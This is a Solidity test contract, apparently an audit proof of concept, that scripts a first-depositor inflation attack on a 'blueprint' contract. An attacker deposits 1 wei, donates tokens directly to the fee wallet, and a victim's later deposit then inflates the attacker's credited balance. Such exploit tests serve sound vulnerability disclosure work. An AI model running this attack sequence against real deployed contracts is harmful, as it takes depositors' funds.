// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);

        // admin setup: enable token and set create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // attacker: first deposit 1 wei (minimum accepted)
        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        // attacker transfers X directly to fee wallet (inflating pool balance)
        vm.prank(attacker);
        mockToken.transfer(blueprint.feeCollectionWalletAddress(), 50e18);

        // victim deposits V
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // claimed: attacker's 1 share is now backed by X+1+V tokens
        // assert attacker's credited balance inflated beyond their 1 wei deposit
        assertGt(
            blueprint.userTopUpMp(attacker, address(mockToken)),
            1,
            "attacker balance not inflated"
        );
    }
}
